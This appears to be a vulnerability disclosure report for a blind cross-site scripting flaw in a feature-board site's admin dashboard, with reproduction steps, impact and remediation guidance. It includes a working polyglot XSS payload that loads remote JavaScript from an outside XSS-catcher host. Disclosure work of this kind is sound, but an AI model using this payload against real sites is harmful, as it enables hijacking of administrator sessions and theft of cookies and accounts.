## Blind XSS Leading to Potential Administrator Account Takeover

**Severity:** Critical  
**Affected Asset:** `https://featureboard.pwnedbox.site/`  
**Affected Functionality:** `admin/view.php?id=5`  

## 1. Vulnerability Description

A Blind Cross-Site Scripting (XSS) vulnerability was identified in the application. The application improperly handles user-controlled input, allowing an attacker to submit specially crafted JavaScript payloads that may execute when the submitted content is subsequently accessed by another user.

Unlike Reflected XSS vulnerabilities, the attacker does not necessarily observe JavaScript execution immediately after submitting the payload. Instead, execution may occur later when a support team member, moderator, or administrator accesses the submitted content through the application's internal dashboard.

This creates an opportunity to target privileged users through their normal workflow, resulting in unauthorized actions or administrative account compromise.

## 2. Steps to Reproduce

1. Navigate to the affected application:

```text
https://featureboard.pwnedbox.site/admin/view.php?id=5
```

2. Locate the functionality that accepts user-controlled input.
3. Submit the following proof-of-concept payload:

```html
javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html " onmouseover=/*&lt;svg/*/onload=(import(/https:\xss.report\c\ezpa/.source))//>
```

4. Submit or save the input successfully.
5. The application accepts the submitted content. JavaScript execution may not be directly observable to the attacker at this stage.
6. When a support team member, moderator, or administrator subsequently accesses the submitted content through the application's internal dashboard, the application renders the injected content.
7. Observe that the injected JavaScript executes in the browser of the user viewing the submitted content.


## 3. Proof of Concept (PoC) & Evidence

**1. Screenshots:**  

<img width="1522" height="935" alt="Screenshot 2026-11-29 120146" src="https://github.com/user-attachments/assets/e0f828d5-f6a1-4d6e-9ed9-cc361bebcee6" />
<img width="1462" height="943" alt="Screenshot 2026-11-29 120138" src="https://github.com/user-attachments/assets/8c37227d-820a-457c-a94a-04df3670585c" />


**2. HTML PoC / Video Evidence:**  
[https://drive.google.com/file/d/1HQ863kJB6KoIaWsPmStYH-Nr5EVU1vO5/view?usp=sharing]

The attached evidence demonstrates the successful execution of the injected JavaScript payload and the potential security impact of the vulnerability.

## 4. Security Impact

An attacker could exploit this vulnerability to target users who access the submitted content, including support team members and administrators.

Potential security impacts include:

- **Administrator Account Compromise:** When an administrator accesses the affected content, the injected JavaScript executes within their authenticated browser session, allowing an attacker to abuse their privileges, perform unauthorized administrative actions, access sensitive information, collect cookies and gain full control over the administrator's account.

- **Sensitive Information Disclosure:** Information accessible to JavaScript within the application's security context may be exposed.
- **Potential Mass Account Takeover:** If the compromised administrator has permissions to manage other user accounts, the vulnerability could be leveraged to compromise additional accounts.

Since the payload may execute when privileged personnel access submitted content during their normal workflow, exploitation does not necessarily require the victim to visit an attacker-controlled website or click a specially crafted link.

The overall impact depends on the privileges of the affected user and the application's security controls.

## 5. Remediation

The following security measures are recommended:

1. **HTML Sanitization:** If HTML input is required, use a reputable HTML sanitization library with a strict allowlist.
2. **Context-Aware Output Encoding:** Properly encode all user-controlled data before rendering it in HTML, JavaScript, attributes, or other output contexts.
3. **Input Validation:** Validate incoming data against the expected format and permitted characters.
4. **Content Security Policy (CSP):** Implement a restrictive CSP to reduce the impact of successful XSS exploitation.
5. **Review Existing Content:** Identify and safely remove or neutralize previously submitted malicious content.
6. **Secure Administrative Interfaces:** Ensure user-submitted content is safely encoded whenever displayed in internal support, moderation, and administrative dashboards.

## 6. References

- https://owasp.org/www-community/attacks/xss/
- https://owasp.org/www-project-web-security-testing-guide/
- https://cwe.mitre.org/data/definitions/79.html
